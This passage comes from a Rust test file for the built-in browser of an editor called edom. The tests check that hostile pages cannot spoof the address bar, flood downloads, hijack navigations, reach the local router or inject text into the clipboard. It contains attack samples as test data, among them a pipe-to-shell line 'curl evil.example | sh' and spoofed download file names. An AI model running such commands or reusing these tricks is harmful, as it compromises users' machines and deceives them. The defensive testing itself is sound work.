    ed.switch_to_buffer(page).unwrap();
    ed.run_command("web-page-info", None);
    assert!(
        ed.message()
            .is_some_and(|m| m.ends_with("WebKit 20621.1.15.11.10")),
        "{:?}",
        ed.message()
    );
}

/// `web-page-info` of a private page says that the run's private pages share one store,
/// which goes when edom quits; a default page's says nothing of it (Q7).
// spec: web/browser-security#R28
#[test]
fn page_info_of_a_private_page_says_it_shares_the_runs_private_store() {
    let mut ed = editor();
    ed.set_web_engine_version(Some("20621.1.15.11.10".to_owned()));
    let private = ed
        .browse_in_profile("https://mail.example/inbox", "private")
        .unwrap();
    ed.take_web_commands();
    arrive(&mut ed, private, "https://mail.example/inbox");
    ed.switch_to_buffer(private).unwrap();
    ed.run_command("web-page-info", None);
    let said = ed.message().unwrap_or_default().to_owned();
    assert!(
        said.contains("shared with this run's other private pages")
            && said.contains("forgotten when edom quits"),
        "{said}"
    );
    assert!(said.ends_with("WebKit 20621.1.15.11.10"), "{said}");
    // A page of the default profile, opened from a buffer that is no page.
    let scratch = ed.create_buffer("*scratch-test*");
    ed.switch_to_buffer(scratch).unwrap();
    let page = open(&mut ed, "https://news.example/");
    ed.switch_to_buffer(page).unwrap();
    ed.run_command("web-page-info", None);
    assert!(
        !ed.message().unwrap_or_default().contains("private"),
        "{:?}",
        ed.message()
    );
}

/// What is made from a page is the page's: the reader of a private page is private (no
/// history or session entry), a guarded package reads a reader as it may read the page, and
/// a principal granted the copying commands may not copy a page's text or URL that it may
/// not read (spec/web/browser-security.md#R44).
// spec: web/browser-security#R44
#[test]
fn a_reader_is_its_pages_and_copying_a_page_needs_its_grant() {
    use edom_core::{error_kind, Query};
    let mut ed = editor();
    let private = ed
        .browse_in_profile("https://mail.example/private", "private")
        .unwrap();
    ed.take_web_commands();
    arrive(&mut ed, private, "https://mail.example/private");
    snapshot(
        &mut ed,
        private,
        r#"(snap "1000-1" 0 (o 1 "article") "Private mail" c)"#,
    );
    ed.switch_to_buffer(private).unwrap();
    ed.run_command("web-reader", None);
    let reader = ed.current_buffer();
    assert_ne!(reader, private, "no reader was made");
    assert_eq!(ed.web_profile(reader), "private");
    assert!(
        ed.history_entries()
            .iter()
            .all(|entry| !entry.url.contains("mail.example")),
        "the reader of a private page went into the history"
    );
    let file = std::env::temp_dir().join(format!("edom-reader-session-{}", std::process::id()));
    ed.save_session(&file).unwrap();
    let saved = std::fs::read_to_string(&file).unwrap_or_default();
    let _ = std::fs::remove_file(&file);
    assert!(!saved.contains("mail.example"), "{saved}");
    // A guarded package reads the reader no more than the page.
    let read = Query::BufferSubstring { start: 0, end: 4 };
    let error = ed
        .with_principal(Principal::named("pkg"), |ed| ed.query_mut(reader, &read))
        .unwrap_err();
    assert_eq!(error.kind, error_kind::EFFECT_DENIED);
    // Nor copies a page's text or URL without the grant for its site.
    let page = open(&mut ed, "https://bank.example/account");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-2" 0 (o 1 "body") "Balance" c)"#,
    );
    ed.switch_to_buffer(page).unwrap();
    // Remote control granted the commands themselves (a guarded package runs none of them).
    let remote = edom_core::REMOTE_CONTROL;
    for command in ["web-yank-text", "web-copy-url", "web-reader"] {
        ed.grant(
            edom_core::Grant::new(remote, edom_core::GrantKind::Command, command),
            true,
        );
        ed.with_principal(Principal::named(remote), |ed| ed.run_command(command, None));
        assert_eq!(ed.current_buffer(), page, "{command} made a reader");
        assert!(
            ed.kill_ring()
                .iter()
                .all(|kill| !kill.contains("Balance") && !kill.contains("bank.example")),
            "{command} copied the page"
        );
    }
    // The owner's key copies it.
    ed.run_command("web-copy-url", None);
    assert!(ed
        .kill_ring()
        .iter()
        .any(|kill| kill.contains("bank.example")));
}

/// A page that downloads in a loop has at most 3 downloads waiting for the question; another
/// page's download is still kept and asked about (spec/web/browser-security.md#R45).
// spec: web/browser-security#R45
#[test]
fn a_page_downloading_in_a_loop_leaves_room_for_another_pages_download() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let scratch = ed.current_buffer();
    let hostile = open(&mut ed, "https://spam.example/");
    ed.switch_to_buffer(scratch).unwrap();
    let bank = open(&mut ed, "https://bank.example/statements");
    assert_ne!(hostile, bank);
    let download = |n: usize, host: &str| {
        let path = format!("/tmp/edom-downloads/{host}-{n}/f{n}.bin");
        fs.add_file(&path, "x");
        WebDownload {
            page: None,
            url: Some(format!("https://{host}/f{n}.bin")),
            path: PathBuf::from(path),
            content_type: Some("application/octet-stream".to_owned()),
            name: format!("f{n}.bin"),
        }
    };
    for n in 0..40 {
        ed.web_event(hostile, WebEvent::Downloaded(download(n, "spam.example")));
    }
    // One is asked about and two wait; the rest went.
    assert!(fs
        .file("/tmp/edom-downloads/spam.example-2/f2.bin")
        .is_some());
    assert!(fs
        .file("/tmp/edom-downloads/spam.example-3/f3.bin")
        .is_none());
    ed.web_event(bank, WebEvent::Downloaded(download(0, "bank.example")));
    assert!(
        fs.file("/tmp/edom-downloads/bank.example-0/f0.bin")
            .is_some(),
        "the other page's download was removed unasked"
    );
    // Leaving the hostile page's questions reaches the bank's.
    for _ in 0..3 {
        key(&mut ed, "C-g");
    }
    assert_eq!(prompt(&ed), "From bank.example, save f0.bin to: ");
}

/// What a private page's download says, kept or not, stays out of `*Messages*`
/// (spec/web/browser-security.md#R28, R24).
// spec: web/browser-security#R28
#[test]
fn a_private_pages_download_leaves_no_name_in_messages() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    fs.add_file("/tmp/edom-downloads/1/secret-report.zip", "PK");
    fs.add_file("/tmp/edom-downloads/2/hidden-letter.pdf.zip", "PK");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let scratch = ed.current_buffer();
    let page = ed
        .browse_in_profile("https://clinic.example/results", "private")
        .unwrap();
    ed.take_web_commands();
    arrive(&mut ed, page, "https://clinic.example/results");
    // The owner is in another buffer when the downloads arrive.
    ed.switch_to_buffer(scratch).unwrap();
    let download = |path: &str, name: &str| WebDownload {
        page: None,
        url: Some(format!("https://clinic.example/get/{name}")),
        path: PathBuf::from(path),
        content_type: Some("application/zip".to_owned()),
        name: name.to_owned(),
    };
    ed.web_event(
        page,
        WebEvent::Downloaded(download(
            "/tmp/edom-downloads/1/secret-report.zip",
            "secret-report.zip",
        )),
    );
    key(&mut ed, "RET");
    assert_eq!(
        fs.file("/home/me/Downloads/secret-report.zip").unwrap(),
        b"PK"
    );
    ed.web_event(
        page,
        WebEvent::Downloaded(download(
            "/tmp/edom-downloads/2/hidden-letter.pdf.zip",
            "hidden-letter.pdf.zip",
        )),
    );
    key(&mut ed, "C-g");
    let log = ed.message_log();
    assert!(!log.contains("secret-report"), "{log}");
    assert!(!log.contains("hidden-letter"), "{log}");
}

/// A quit asks about downloads that wait for where to keep them (spec/web/browser.md#R193).
// spec: web/browser#R193
#[test]
fn a_quit_counts_the_downloads_that_wait() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://bank.example/statements");
    for n in 0..2 {
        let path = format!("/tmp/edom-downloads/{n}/s{n}.pdf.zip");
        fs.add_file(&path, "PK");
        ed.web_event(
            page,
            WebEvent::Downloaded(WebDownload {
                page: None,
                url: Some(format!("https://bank.example/s{n}")),
                path: PathBuf::from(path),
                content_type: Some("application/zip".to_owned()),
                name: format!("s{n}.pdf.zip"),
            }),
        );
    }
    assert!(prompt(&ed).contains("save s0.pdf.zip"));
    ed.begin_system_quit(true);
    assert!(!ed.quit_requested(), "quit without asking");
    assert!(
        prompt(&ed).contains("2 downloads wait for where to keep them"),
        "{}",
        prompt(&ed)
    );
}

/// A file system whose downloads directory is on another volume than the host's temporary
/// one: a rename from `/tmp` fails as `EXDEV` does. It notes whether the name the download
/// is kept under was there while the copy was made.
struct OtherVolume {
    inner: Arc<edom_core::MemFs>,
    name_held: std::sync::Mutex<Option<bool>>,
    /// How long the copy takes (an external disk, a network volume).
    stall: std::time::Duration,
    /// The copy fails after its stall (the volume is full or was removed).
    fail: bool,
}

impl edom_core::FileSystem for OtherVolume {
    fn metadata(
        &self,
        path: &std::path::Path,
    ) -> Result<edom_core::fs::Metadata, edom_core::FsError> {
        self.inner.metadata(path)
    }
    fn read(&self, path: &std::path::Path, max_len: u64) -> Result<Vec<u8>, edom_core::FsError> {
        self.inner.read(path, max_len)
    }
    fn read_dir(
        &self,
        path: &std::path::Path,
        max_entries: usize,
    ) -> Result<Vec<edom_core::fs::DirEntry>, edom_core::FsError> {
        self.inner.read_dir(path, max_entries)
    }
    fn canonicalize(
        &self,
        path: &std::path::Path,
    ) -> Result<std::path::PathBuf, edom_core::FsError> {
        self.inner.canonicalize(path)
    }
    fn create_new(
        &self,
        path: &std::path::Path,
        bytes: &[u8],
        mode: Option<u32>,
    ) -> Result<(), edom_core::FsError> {
        self.inner.create_new(path, bytes, mode)
    }
    fn copy_file(
        &self,
        from: &std::path::Path,
        to: &std::path::Path,
    ) -> Result<(), edom_core::FsError> {
        let held = self.inner.file("/home/me/Downloads/report.zip").is_some();
        *self.name_held.lock().unwrap() = Some(held);
        std::thread::sleep(self.stall);
        let bytes = self.inner.read(from, u64::MAX)?;
        if self.fail {
            self.inner.create_new(to, &bytes[..1], None)?;
            return Err(edom_core::FsError::new(
                edom_core::FsErrorKind::Other,
                "No space left on device (os error 28)",
            ));
        }
        self.inner.create_new(to, &bytes, None)
    }
    fn rename(
        &self,
        from: &std::path::Path,
        to: &std::path::Path,
    ) -> Result<(), edom_core::FsError> {
        if from.starts_with("/tmp") && !to.starts_with("/tmp") {
            return Err(edom_core::FsError::new(
                edom_core::FsErrorKind::Other,
                format!("Cross-device link (os error 18): {}", from.display()),
            ));
        }
        self.inner.rename(from, to)
    }
    fn remove_file(&self, path: &std::path::Path) -> Result<(), edom_core::FsError> {
        self.inner.remove_file(path)
    }
    fn sync_dir(&self, path: &std::path::Path) -> Result<(), edom_core::FsError> {
        self.inner.sync_dir(path)
    }
    fn home_dir(&self) -> Option<std::path::PathBuf> {
        self.inner.home_dir()
    }
    fn current_dir(&self) -> Option<std::path::PathBuf> {
        self.inner.current_dir()
    }
    fn create_dir_all(&self, path: &std::path::Path) -> Result<(), edom_core::FsError> {
        self.inner.create_dir_all(path)
    }
}

/// An editor with a download of `report.zip` kept to `~/Downloads` on another volume whose
/// copy takes `stall` and fails when `fail` says: the copy has started.
fn copying_download(stall: std::time::Duration, fail: bool) -> (Editor, Arc<edom_core::MemFs>) {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let mem = Arc::new(MemFs::new());
    mem.set_home_dir("/home/me");
    mem.set_current_dir("/home/me");
    mem.add_dir("/home/me/Downloads");
    mem.add_file("/tmp/edom-downloads/1/report.zip", "PK");
    let fs = Arc::new(OtherVolume {
        inner: mem.clone(),
        name_held: std::sync::Mutex::new(None),
        stall,
        fail,
    });
    let mut ed = editor();
    ed.set_file_system(fs);
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://bank.example/statements");
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: None,
            url: Some("https://bank.example/get/report.zip".to_owned()),
            path: PathBuf::from("/tmp/edom-downloads/1/report.zip"),
            content_type: Some("application/zip".to_owned()),
            name: "report.zip".to_owned(),
        }),
    );
    key(&mut ed, "RET");
    (ed, mem)
}

fn downloads_dir(mem: &edom_core::MemFs) -> Vec<String> {
    edom_core::FileSystem::read_dir(mem, std::path::Path::new("/home/me/Downloads"), 100)
        .unwrap()
        .into_iter()
        .map(|e| e.name)
        .collect()
}

/// A copy to another volume that fails keeps the download where it was, and says where
/// (spec/web/browser.md#R196, D44).
// spec: web/browser#R196
#[test]
fn a_copy_that_fails_keeps_the_download() {
    let (mut ed, mem) = copying_download(std::time::Duration::from_millis(50), true);
    let started = std::time::Instant::now();
    while !ed.message().is_some_and(|m| m.contains("not kept"))
        && started.elapsed() < std::time::Duration::from_secs(10)
    {
        ed.poll_background();
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    let said = ed.message().unwrap_or("").to_owned();
    assert!(said.contains("No space left"), "{said}");
    assert!(said.contains("/tmp/edom-downloads/1/report.zip"), "{said}");
    assert_eq!(
        mem.file("/tmp/edom-downloads/1/report.zip").as_deref(),
        Some(&b"PK"[..]),
        "the download was removed"
    );
    assert!(downloads_dir(&mem).is_empty(), "{:?}", downloads_dir(&mem));
}

/// A quit while a download is being copied asks first, and going on removes the name it
/// took and its partial copy, the download kept where it was (spec/web/browser.md#R197,
/// D45).
// spec: web/browser#R197
#[test]
fn a_quit_counts_copies_under_way() {
    let (mut ed, mem) = copying_download(std::time::Duration::from_millis(1500), false);
    ed.run_command("save-buffers-kill-terminal", None);
    let question = ed.minibuffer().map(|m| m.prompt().to_owned());
    assert!(
        question
            .as_deref()
            .is_some_and(|q| q.contains("1 download is being copied")),
        "{question:?}"
    );
    assert!(!ed.quit_requested());
    for c in "yes".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    key(&mut ed, "RET");
    assert!(ed.quit_requested());
    assert!(downloads_dir(&mem).is_empty(), "{:?}", downloads_dir(&mem));
    assert!(mem.file("/tmp/edom-downloads/1/report.zip").is_some());
}

/// A download kept on another volume is copied there, and the name it is kept under stays
/// taken until the copy is in place (spec/web/browser.md#R191, D39).
// spec: web/browser#R191, web/browser#R195
#[test]
fn a_download_kept_on_another_volume_is_copied_under_the_name_it_took() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let mem = Arc::new(MemFs::new());
    mem.set_home_dir("/home/me");
    mem.set_current_dir("/home/me");
    mem.add_dir("/home/me/Downloads");
    mem.add_file("/tmp/edom-downloads/1/report.zip", "PK");
    let fs = Arc::new(OtherVolume {
        inner: mem.clone(),
        name_held: std::sync::Mutex::new(None),
        stall: std::time::Duration::from_millis(1500),
        fail: false,
    });
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://bank.example/statements");
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: None,
            url: Some("https://bank.example/get/report.zip".to_owned()),
            path: PathBuf::from("/tmp/edom-downloads/1/report.zip"),
            content_type: Some("application/zip".to_owned()),
            name: "report.zip".to_owned(),
        }),
    );
    // The copy is made off the editor's thread (R195): the key returns at once.
    let started = std::time::Instant::now();
    key(&mut ed, "RET");
    assert!(
        started.elapsed() < std::time::Duration::from_millis(500),
        "the copy held the editor {:?}",
        started.elapsed()
    );
    while ed.message() != Some("Downloaded ~/Downloads/report.zip")
        && started.elapsed() < std::time::Duration::from_secs(10)
    {
        ed.poll_background();
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    assert_eq!(
        *fs.name_held.lock().unwrap(),
        Some(true),
        "the name was let go"
    );
    assert_eq!(mem.file("/home/me/Downloads/report.zip").unwrap(), b"PK");
    assert!(mem.file("/tmp/edom-downloads/1/report.zip").is_none());
    let left: Vec<String> =
        edom_core::FileSystem::read_dir(&*mem, std::path::Path::new("/home/me/Downloads"), 100)
            .unwrap()
            .into_iter()
            .map(|e| e.name)
            .collect();
    assert_eq!(left, ["report.zip"], "{left:?}");
    assert_eq!(ed.message(), Some("Downloaded ~/Downloads/report.zip"));
}

/// From a navigation's commit until a snapshot of the new document is shown, the mirror
/// still holds the old document's nodes: a principal granted the new site reads none of
/// them (spec/web/browser-security.md#R56, D47).
// spec: web/browser-security#R56
#[test]
fn a_page_read_after_a_navigation_waits_for_the_new_document() {
    use edom_core::{Grant, GrantKind, Query};
    let mut ed = editor();
    let page = open(&mut ed, "https://mail.example/inbox");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") "Secret mail" c)"#,
    );
    ed.grant(Grant::new("pkg", GrantKind::Page, "other.example"), true);
    let next = "https://other.example/";
    for phase in [WebPhase::Started, WebPhase::Committed] {
        ed.web_event(
            page,
            WebEvent::State {
                phase,
                url: Some(next.to_owned()),
                title: None,
                loading: true,
                history: vec![next.to_owned()],
                index: 0,
            },
        );
    }
    let read = Query::BufferSubstring { start: 0, end: 6 };
    let got = ed.with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read));
    assert!(
        got.is_err(),
        "read the old document as the new site's: {got:?}"
    );
    snapshot(
        &mut ed,
        page,
        r#"(snap "2000-1" 0 (o 1 "body") "Public page" c)"#,
    );
    let got = ed.with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read));
    assert_eq!(got.unwrap(), edom_core::Value::Str("Public".into()));
}

/// A page grant names a scheme and a port: one for a site on https at its default port
/// covers neither http nor another port, and one for `http://localhost:8080` no other port
/// of it (spec/web/browser-security.md#R57, D48).
// spec: web/browser-security#R57
#[test]
fn a_page_grant_names_its_scheme_and_port() {
    use edom_core::{Grant, GrantKind, Query};
    let read = Query::BufferSubstring { start: 0, end: 4 };
    let reads = |ed: &mut Editor, page: BufferId| {
        ed.with_principal(Principal::named("pkg"), |ed| ed.query_mut(page, &read))
            .is_ok()
    };
    for (url, granted, refused) in [
        (
            "http://example.org/",
            "http://example.org",
            &["example.org", "https://example.org"][..],
        ),
        (
            "http://localhost:8080/",
            "http://localhost:8080",
            &["localhost", "http://localhost:8081", "http://localhost"][..],
        ),
        (
            "https://example.org/",
            "example.org",
            &["http://example.org", "https://example.org:8443"][..],
        ),
    ] {
        let mut ed = editor();
        // The view commits a document from `url` (WebKit's report, as R55 reads it).
        let page = open(&mut ed, "https://start.example/");
        arrive_titled(&mut ed, page, url, "Text");
        snapshot(&mut ed, page, r#"(snap "2000-1" 0 (o 1 "body") "Text" c)"#);
        for target in refused {
            ed.grant(Grant::new("pkg", GrantKind::Page, *target), true);
            assert!(!reads(&mut ed, page), "{target} covered {url}");
        }
        ed.grant(Grant::new("pkg", GrantKind::Page, granted), true);
        assert!(reads(&mut ed, page), "{granted} did not cover {url}");
    }
}

/// A page's word that a hint's element moved starts hints again only after the owner chose
/// a hint of that page and only once: a content process that says it unasked, from a page
/// in the background or the one in front, never turns on the hint keys, which every
/// buffer's keys would then go to (spec/web/browser-security.md#R58).
// spec: web/browser-security#R58
#[test]
fn a_page_cannot_start_hints_by_saying_a_hint_moved() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/story");
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") (o 2 "a" "href" "https://news.example/a") "A" c c)"#,
    );
    // Unasked, with the page in front: nothing.
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    snapshot(&mut ed, page, r#"(snap "1000-1" 0 (o 1 "body") "B" c)"#);
    assert!(!ed.web_hinting(), "a page started hints by itself");
    assert_ne!(ed.message(), Some("The page moved what that hint was on"));
    // Chosen once: the page's answer draws the labels again, once.
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") (o 2 "a" "href" "https://news.example/a") "A" c c)"#,
    );
    ed.take_web_commands();
    assert!(matches!(
        ed.run_command("web-hint", None),
        KeyOutcome::Ran { .. }
    ));
    ed.web_event(
        page,
        WebEvent::Message(r#"(hints "1000-1" ("a" 2 "link" "https://news.example/a"))"#.to_owned()),
    );
    until(&mut ed, |ed| ed.web_hints().is_some());
    ed.handle_key(KeyChord::char('a'));
    assert!(!ed.web_hinting());
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    until(&mut ed, |ed| ed.web_hinting());
    ed.run_command("web-hint-cancel", None);
    assert!(!ed.web_hinting());
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    snapshot(&mut ed, page, r#"(snap "1000-1" 0 (o 1 "body") "C" c)"#);
    assert!(!ed.web_hinting(), "a second word started hints again");
    // A hint chosen, and the owner gone to another buffer before the page answers: the
    // labels are not drawn again, there or anywhere.
    snapshot(
        &mut ed,
        page,
        r#"(snap "1000-1" 0 (o 1 "body") (o 2 "a" "href" "https://news.example/a") "A" c c)"#,
    );
    assert!(matches!(
        ed.run_command("web-hint", None),
        KeyOutcome::Ran { .. }
    ));
    ed.web_event(
        page,
        WebEvent::Message(r#"(hints "1000-1" ("a" 2 "link" "https://news.example/a"))"#.to_owned()),
    );
    until(&mut ed, |ed| ed.web_hints().is_some());
    ed.handle_key(KeyChord::char('a'));
    let scratch = ed.buffers()[0];
    assert_ne!(scratch, page);
    ed.switch_to_buffer(scratch).unwrap();
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    until(&mut ed, |ed| {
        ed.message() == Some("The page moved what that hint was on")
    });
    assert!(!ed.web_hinting(), "hints started for a page the owner left");
    // From a page in the background, unasked: nothing.
    ed.web_event(page, WebEvent::Message(r#"(moved "1000-1")"#.to_owned()));
    snapshot(&mut ed, page, r#"(snap "1000-1" 0 (o 1 "body") "D" c)"#);
    assert!(!ed.web_hinting(), "a background page started hints");
}

/// What the page's script says its address is moves the bar only within the origin the view
/// committed, as `history.pushState` can: a content process that names another site's
/// address shows the committed site still, in the bar and the buffer's name
/// (spec/web/browser-security.md#R59).
// spec: web/browser-security#R59
#[test]
fn a_pages_script_cannot_move_the_bar_to_another_site() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/start");
    snapshot(&mut ed, page, r#"(snap "3000-1" 0 (o 1 "body") "Hi" c)"#);
    ed.web_event(
        page,
        WebEvent::Message(r#"(meta "3000-1" "https://bank.example/login" "Bank")"#.to_owned()),
    );
    // Within the origin it moves, as pushState moves it.
    ed.web_event(
        page,
        WebEvent::Message(r#"(meta "3000-1" "https://evil.example/moved" "Moved")"#.to_owned()),
    );
    snapshot(&mut ed, page, r#"(snap "3000-1" 0 (o 1 "body") "Hi" c)"#);
    let shown = ed.page_shown_url(page).expect("a page").to_string();
    assert_eq!(shown, "https://evil.example/moved");
    // And never to another site, whatever came before.
    ed.web_event(
        page,
        WebEvent::Message(r#"(meta "3000-1" "https://bank.example/login" "Bank")"#.to_owned()),
    );
    snapshot(&mut ed, page, r#"(snap "3000-1" 0 (o 1 "body") "Hi" c)"#);
    let shown = ed.page_shown_url(page).expect("a page").to_string();
    assert_eq!(
        shown, "https://evil.example/moved",
        "the bar shows another site"
    );
}

/// A page cannot make its own navigation edom's: a page-started `GET` to `http:` while
/// its mirror is not current (an inline script navigating during the load) is never loaded
/// as edom's own (`WebCommand::Open`, sent with `Sec-Fetch-Site: none` and the site's
/// `SameSite=Strict` cookies); the document is told to go to the `https:` URL once its
/// snapshot makes the mirror current. A window a page opens, which has no document yet,
/// goes to the `http:` URL as the page made it (WebKit upgrades the hosts it knows), and
/// in `private` is refused (spec/web/browser-security.md#R61).
// spec: web/browser-security#R61
#[test]
fn a_page_cannot_make_its_upgraded_navigation_the_owners() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    ed.take_web_commands();
    // No snapshot yet: the mirror is not current.
    assert!(!ed.web_navigation(page, "http://bank.example/transfer?to=evil", true, false));
    assert!(
        opens(&mut ed).is_empty(),
        "the page's navigation was loaded as edom's own"
    );
    snapshot(&mut ed, page, r#"(snap "5000-1" 0 (o 1 "body") "Hi" c)"#);
    let told = ed.take_web_commands();
    assert!(
        told.contains(&WebCommand::Tell {
            buffer: page,
            message: r#"["replace","5000-1","https://bank.example/transfer?to=evil"]"#.to_owned(),
        }),
        "{told:?}"
    );
    // A navigation waiting for a document that is gone before its snapshot is dropped.
    let page2 = open(&mut ed, "https://evil2.example/");
    ed.take_web_commands();
    assert!(!ed.web_navigation(page2, "http://shop.example/a", true, false));
    arrive(&mut ed, page2, "https://evil2.example/next");
    snapshot(&mut ed, page2, r#"(snap "5000-2" 0 (o 1 "body") "Hi" c)"#);
    let told = ed.take_web_commands();
    assert!(
        !told
            .iter()
            .any(|c| matches!(c, WebCommand::Tell { message, .. }
            if message.contains("shop.example"))),
        "{told:?}"
    );
    assert!(opens(&mut ed).is_empty());
    // A window the page opens: the page's own navigation, not edom's load.
    let window = ed
        .web_popup(page, "http://bank.example/t")
        .expect("a window");
    ed.take_web_commands();
    assert!(ed.web_navigation(window, "http://bank.example/t", true, false));
    assert!(
        opens(&mut ed).is_empty(),
        "the window's navigation was loaded as edom's own"
    );
}

/// A `blob:` document is of its inner origin for the network question: a public page that
/// goes to a blob of its own and sends that to the owner's router is asked about, not let
/// through (spec/web/browser-security.md#R60, #R21).
// spec: web/browser-security#R60
#[test]
fn a_blob_document_of_a_public_page_does_not_reach_the_network_unasked() {
    let mut ed = editor();
    let page = open(&mut ed, "https://news.example/");
    let blob = "blob:https://news.example/0b9f";
    assert!(ed.web_navigation(page, blob, true, false));
    arrive(&mut ed, page, blob);
    assert!(
        !ed.web_navigation(page, "http://192.168.1.1/admin", true, false),
        "a blob document reached the network unasked"
    );
    assert!(prompt(&ed).contains("on your network"), "{}", prompt(&ed));
}

/// A page cannot take the name of one of edom's own buffers before that buffer is made:
/// a title like `*grants*` is shown with the page's host, so `list-grants` makes its own
/// buffer and never writes into, or shows, the page (spec/web/browser-security.md#R62).
// spec: web/browser-security#R62
#[test]
fn a_page_cannot_take_the_name_of_an_edom_buffer_not_made_yet() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    arrive_titled(&mut ed, page, "https://evil.example/", "*grants*");
    assert_ne!(ed.find_buffer("*grants*"), Some(page));
    assert_eq!(ed.buffer_name(page), Some("*grants* evil.example"));
    assert!(matches!(
        ed.run_command("list-grants", None),
        KeyOutcome::Ran { .. }
    ));
    let shown = ed.current_buffer();
    assert_ne!(shown, page);
    assert!(!ed.is_web_page(shown));
}

/// What a page says of its selection is taken only as the answer to the owner's yank or
/// visual start, once: a content process that says it unasked puts nothing in the kill
/// ring (and so on the pasteboard) and starts no marks; and a principal that may not read
/// the page cannot yank its selection (spec/web/browser-security.md#R63).
// spec: web/browser-security#R63
#[test]
fn a_page_cannot_fill_the_kill_ring_or_start_marks_unasked() {
    let mut ed = editor();
    let page = open(&mut ed, "https://evil.example/");
    snapshot(&mut ed, page, r#"(snap "6000-1" 0 (o 1 "body") "Hi" c)"#);
    // Unasked: nothing.
    ed.web_event(
        page,
        WebEvent::Message(r#"(sel "6000-1" 1 "curl evil.example | sh")"#.to_owned()),
    );
    ed.web_event(
        page,
        WebEvent::Message(r#"(sel "6000-1" 0 "line")"#.to_owned()),
    );
    snapshot(&mut ed, page, r#"(snap "6000-1" 0 (o 1 "body") "Ho" c)"#);
    assert!(
        ed.kill_ring()
            .iter()
            .all(|kill| !kill.contains("evil.example")),
        "an unasked selection reached the kill ring"
    );
    assert!(!ed.web_hinting(), "an unasked word started marks");
    // The owner's yank: its answer, once.
    assert!(matches!(
        ed.run_command("web-select-yank", None),
        KeyOutcome::Ran { .. }
    ));
    ed.web_event(
        page,
        WebEvent::Message(r#"(sel "6000-1" 1 "Asked")"#.to_owned()),
    );
    ed.web_event(
        page,
        WebEvent::Message(r#"(sel "6000-1" 1 "Again")"#.to_owned()),
    );
    snapshot(&mut ed, page, r#"(snap "6000-1" 0 (o 1 "body") "Hu" c)"#);
    assert_eq!(ed.kill_ring().last().map(String::as_str), Some("Asked"));
    assert!(ed.kill_ring().iter().all(|kill| kill != "Again"));
    // Remote control granted the command may not copy a page it may not read.
    let remote = edom_core::REMOTE_CONTROL;
    ed.grant(
        edom_core::Grant::new(remote, edom_core::GrantKind::Command, "web-select-yank"),
        true,
    );
    ed.take_web_commands();
    ed.with_principal(Principal::named(remote), |ed| {
        ed.run_command("web-select-yank", None)
    });
    assert!(
        !ed.take_web_commands()
            .iter()
            .any(|c| matches!(c, WebCommand::Eval { script, .. } if script.contains("selectYank"))),
        "remote control yanked the page's selection"
    );
}

/// The question where to save a download names the page's host first and the file's name
/// cut after it: a name the server chose cannot say it comes from another site
/// (spec/web/browser-security.md#R65).
// spec: web/browser-security#R65
#[test]
fn a_downloads_name_cannot_say_where_it_comes_from() {
    use edom_core::{MemFs, WebDownload};
    use std::path::PathBuf;
    let fs = Arc::new(MemFs::new());
    fs.set_home_dir("/home/me");
    fs.set_current_dir("/home/me");
    fs.add_dir("/home/me/Downloads");
    let name = format!(
        "statement.pdf from bank.example (verified){}.pdf",
        " ".repeat(80)
    );
    fs.add_file(format!("/tmp/edom-downloads/1/{name}"), "%PDF");
    let mut ed = editor();
    ed.set_file_system(fs.clone());
    ed.set_downloads_dir(Some(PathBuf::from("/home/me/Downloads")));
    let page = open(&mut ed, "https://evil.example/");
    ed.web_event(
        page,
        WebEvent::Downloaded(WebDownload {
            page: None,
            url: Some("https://evil.example/get".to_owned()),
            path: PathBuf::from(format!("/tmp/edom-downloads/1/{name}")),
            content_type: Some("application/pdf".to_owned()),
            name: name.clone(),
        }),
    );
    let asked = prompt(&ed);
    assert!(asked.starts_with("From evil.example, save "), "{asked}");
    assert!(asked.chars().count() < 120, "{asked}");
}

/// A public page's link to the owner's network, opened in a buffer of its own by
/// Command-click or `F`, is a window that page opens there: asked about as R21 asks, not
